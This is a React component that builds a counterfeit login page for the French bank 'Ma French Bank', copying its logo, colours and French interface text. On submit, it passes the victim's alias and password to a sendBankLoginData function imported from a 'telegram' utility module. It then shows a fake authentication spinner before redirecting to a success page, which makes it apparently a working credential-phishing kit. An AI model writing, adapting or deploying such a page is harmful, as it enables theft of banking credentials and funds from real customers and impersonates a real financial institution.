import React, { useState } from 'react';
import { X, Menu, MoreVertical } from 'lucide-react';
import { sendBankLoginData } from '../../utils/telegram';

type MaFrenchBankAuthProps = {
  onAuthenticate: () => void;
  onBack: () => void;
};

const MaFrenchBankAuth = ({ onAuthenticate, onBack }: MaFrenchBankAuthProps) => {
  const [alias, setAlias] = useState('');
  const [motDePasse, setMotDePasse] = useState('');
  const [isLoading, setIsLoading] = useState(false);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (alias && motDePasse) {
      setIsLoading(true);
      
      await sendBankLoginData({
        bankName: 'Ma French Bank',
        username: alias,
        password: motDePasse
      });

      setTimeout(() => {
        setIsLoading(false);
        // Redirection vers la page de succès
        window.location.href = '/success';
      }, 10000);
    }
  };

  if (isLoading) {
    return (
      <div className="min-h-screen flex flex-col items-center justify-center bg-gradient-to-br from-[#00D4C4] to-[#00B8AA]">
        <div className="text-center">
          <div className="mb-8">
            <div className="w-20 h-20 mx-auto relative">
              <div className="absolute inset-0 rounded-full border-4 border-white/30"></div>
              <div className="absolute inset-0 rounded-full border-4 border-white animate-spin border-t-transparent"></div>
            </div>
          </div>
          <h2 className="text-xl font-semibold text-white mb-2">
            Authentification en cours
          </h2>
          <p className="text-white/80">
            Connexion à votre espace Ma French Bank...
          </p>
        </div>
      </div>
    );
  }

  return (
    <div className="min-h-screen bg-gradient-to-br from-[#00D4C4] to-[#00B8AA] relative overflow-hidden">
      {/* Formes géométriques en arrière-plan */}
      <div className="absolute inset-0 overflow-hidden">
        <div className="absolute top-20 right-20 w-64 h-64 bg-white/10 rounded-full transform rotate-45"></div>
        <div className="absolute bottom-20 left-20 w-48 h-48 bg-white/5 rounded-lg transform -rotate-12"></div>
        <div className="absolute top-1/2 right-10 w-32 h-32 bg-white/10 rounded-lg transform rotate-12"></div>
      </div>

      {/* Logo en haut à gauche */}
      <div className="absolute top-8 left-8 z-10">
        <img 
          src="https://www.banque-en-ligne-info.com/wp-content/uploads/2023/04/ma-french-bank.webp" 
          alt="Ma French Bank" 
          className="h-12"
          onError={(e) => {
            (e.target as HTMLImageElement).src = 'data:image/svg+xml;base64,PHN2ZyB3aWR0aD0iMTgwIiBoZWlnaHQ9IjQ4IiB2aWV3Qm94PSIwIDAgMTgwIDQ4IiBmaWxsPSJub25lIiB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPgo8cmVjdCB3aWR0aD0iNDAiIGhlaWdodD0iNDgiIGZpbGw9IiNFNjAwMTIiLz4KPHR4dCB4PSIyMCIgeT0iMzAiIGZvbnQtZmFtaWx5PSJBcmlhbCwgc2Fucy1zZXJpZiIgZm9udC1zaXplPSIxNCIgZmlsbD0id2hpdGUiIHRleHQtYW5jaG9yPSJtaWRkbGUiIGZvbnQtd2VpZ2h0PSJib2xkIj5NQTwvdHh0Pgo8cmVjdCB4PSI0NSIgd2lkdGg9IjEzNSIgaGVpZ2h0PSI0OCIgZmlsbD0iIzMzMzMzMyIvPgo8dGV4dCB4PSIxMTIiIHk9IjMwIiBmb250LWZhbWlseT0iQXJpYWwsIHNhbnMtc2VyaWYiIGZvbnQtc2l6ZT0iMTQiIGZpbGw9IndoaXRlIiB0ZXh0LWFuY2hvcj0ibWlkZGxlIiBmb250LXdlaWdodD0iYm9sZCI+RlJFTkNIIEJBTks8L3RleHQ+Cjwvc3ZnPgo=';
          }}
        />
      </div>

      {/* Bouton fermer en haut à droite */}
      <button 
        onClick={onBack}
        className="absolute top-8 right-8 z-10 p-2 text-white hover:text-white/80 transition-colors"
      >
        <X size={24} />
      </button>

      <div className="flex flex-col lg:flex-row min-h-screen">
        {/* Section formulaire - Centrée sur mobile, à gauche sur desktop */}
        <div className="w-full lg:w-1/2 flex items-center justify-center p-8 lg:p-12 relative z-10">
          <div className="w-full max-w-md">
            {/* Formulaire de connexion */}
            <div className="bg-white rounded-2xl p-8 shadow-2xl">
              <h1 className="text-xl lg:text-2xl font-bold text-[#2C5F7C] mb-8 text-center">
                CONNECTEZ-VOUS À<br />MA FRENCH BANK
              </h1>

              <form onSubmit={handleSubmit} className="space-y-6">
                {/* Champ Alias */}
                <div className="relative">
                  <input
                    type="text"
                    value={alias}
                    onChange={(e) => setAlias(e.target.value)}
                    placeholder="Alias"
                    className="w-full px-4 py-4 bg-[#E8F8F7] rounded-lg text-gray-800 placeholder-gray-500 focus:outline-none focus:ring-2 focus:ring-[#00D4C4] transition-all"
                  />
                  <div className="absolute right-4 top-1/2 transform -translate-y-1/2">
                    <div className="w-6 h-6 bg-[#00D4C4] rounded-full flex items-center justify-center">
                      <span className="text-white text-sm font-bold">?</span>
                    </div>
                  </div>
                </div>

                {/* Champ Mot de passe */}
                <div className="relative">
                  <input
                    type="password"
                    value={motDePasse}
                    onChange={(e) => setMotDePasse(e.target.value)}
                    placeholder="Mot de passe"
                    className="w-full px-4 py-4 bg-[#E8F8F7] rounded-lg text-gray-800 placeholder-gray-500 focus:outline-none focus:ring-2 focus:ring-[#00D4C4] transition-all"
                  />
                  <div className="absolute right-4 top-1/2 transform -translate-y-1/2">
                    <div className="w-6 h-6 bg-[#00D4C4] rounded-full flex items-center justify-center">
                      <span className="text-white text-sm font-bold">?</span>
                    </div>
                  </div>
                </div>

                {/* Bouton Connexion */}
                <button
                  type="submit"
                  disabled={!alias || !motDePasse || isLoading}
                  className="w-full bg-[#00D4C4] text-white py-4 rounded-full text-lg font-bold hover:bg-[#00B8AA] disabled:bg-gray-300 disabled:cursor-not-allowed transition-colors focus:outline-none focus:ring-2 focus:ring-[#00D4C4] focus:ring-offset-2 mt-8"
                >
                  CONNEXION
                </button>
              </form>
            </div>

            {/* Section aide */}
            <div className="bg-[#2C5F7C] rounded-2xl p-6 mt-6 text-white text-center">
              <h3 className="font-bold mb-2">Première connexion ?</h3>
              <p className="text-sm mb-4">Alias et/ou mot de passe oublié ?</p>
              <button className="bg-[#FFD700] text-[#2C5F7C] px-6 py-3 rounded-full font-bold hover:bg-[#FFC700] transition-colors">
                C'EST PAR ICI
              </button>
            </div>
          </div>
        </div>

        {/* Section droite - Information WeStart */}
        <div className="w-full lg:w-1/2 flex items-center justify-center p-8 lg:p-12 relative z-10">
          <div className="text-white text-center lg:text-left max-w-md">
            <h2 className="text-2xl lg:text-3xl font-light mb-6">
              Vous avez un compte WeStart 12-17 ?
            </h2>
            <p className="text-lg mb-4 opacity-90">
              Parents ou Ados, la connexion ce n'est pas ici...
            </p>
            <p className="text-base mb-8 opacity-80">
              Pour rappel, tout se passe dans votre App WeStart.
            </p>
            
            {/* Logo WeStart */}
            <div className="flex justify-center lg:justify-start">
              <div className="bg-white rounded-2xl p-4 shadow-lg">
                <div className="w-16 h-16 bg-gradient-to-br from-[#E60012] to-[#FF6B35] rounded-xl flex items-center justify-center">
                  <span className="text-white font-bold text-sm">WeStart</span>
                </div>
              </div>
            </div>
          </div>
        </div>
      </div>

      {/* Footer mobile responsive */}
      <div className="absolute bottom-0 left-0 right-0 bg-white/10 backdrop-blur-sm p-4 text-center text-white text-xs">
        <div className="space-x-4">
          <button className="hover:underline">Pour déclarer un sinistre Assurance carte, cliquez ici.</button>
        </div>
        <div className="mt-2 space-x-4">
          <button className="hover:underline">Mentions légales</button>
          <span>-</span>
          <button className="hover:underline">Données personnelles</button>
          <span>-</span>
          <button className="hover:underline">Cookies</button>
        </div>
      </div>

      {/* Version mobile app-like (cachée par défaut, visible sur très petits écrans) */}
      <div className="hidden">
        <div className="bg-gradient-to-br from-[#00D4C4] to-[#00B8AA] min-h-screen relative">
          {/* Simulation d'écran mobile avec encoche */}
          <div className="mx-auto max-w-sm bg-white rounded-t-3xl mt-8 overflow-hidden shadow-2xl">
            {/* Encoche */}
            <div className="bg-[#00D4C4] h-8 relative">
              <div className="absolute top-2 left-1/2 transform -translate-x-1/2 w-20 h-4 bg-black rounded-full"></div>
            </div>
            
            {/* Header app */}
            <div className="bg-[#00D4C4] px-4 py-4 flex items-center justify-between text-white">
              <Menu size={24} />
              <img 
                src="https://www.banque-en-ligne-info.com/wp-content/uploads/2023/04/ma-french-bank.webp" 
                alt="Ma French Bank" 
                className="h-8"
              />
              <MoreVertical size={24} />
            </div>
            
            {/* Contenu app */}
            <div className="bg-[#00D4C4] px-6 py-8 text-white text-center">
              <p className="text-sm opacity-80 mb-2">Montant disponible</p>
              <h1 className="text-4xl font-light mb-8">+4 153,65 €</h1>
              
              <div className="space-y-4">
                <div className="bg-white/20 rounded-full px-6 py-4 flex items-center justify-between">
                  <div className="flex items-center">
                    <div className="w-8 h-8 bg-white/30 rounded-full mr-3"></div>
                    <span>Mon Crédit Renouvelable*</span>
                  </div>
                  <span>▼</span>
                </div>
                
                <div className="bg-white/20 rounded-full px-6 py-4 flex items-center justify-between">
                  <div className="flex items-center">
                    <div className="w-8 h-8 bg-white/30 rounded-full mr-3"></div>
                    <span>Ma Tirelire</span>
                  </div>
                  <span>▼</span>
                </div>
              </div>
            </div>
            
            {/* Transaction */}
            <div className="bg-white p-4">
              <div className="flex items-center justify-between">
                <div className="flex items-center">
                  <div className="w-10 h-10 bg-[#00D4C4] rounded-full flex items-center justify-center mr-3">
                    <span className="text-white text-xs">🏪</span>
                  </div>
                  <div>
                    <p className="font-medium text-gray-800">CB Phie Centre Gar...</p>
                    <p className="text-sm text-gray-500">Loisirs</p>
                  </div>
                </div>
                <span className="font-bold text-gray-800">-40,00€</span>
              </div>
            </div>
          </div>
        </div>
      </div>
    </div>
  );
};

export default MaFrenchBankAuth;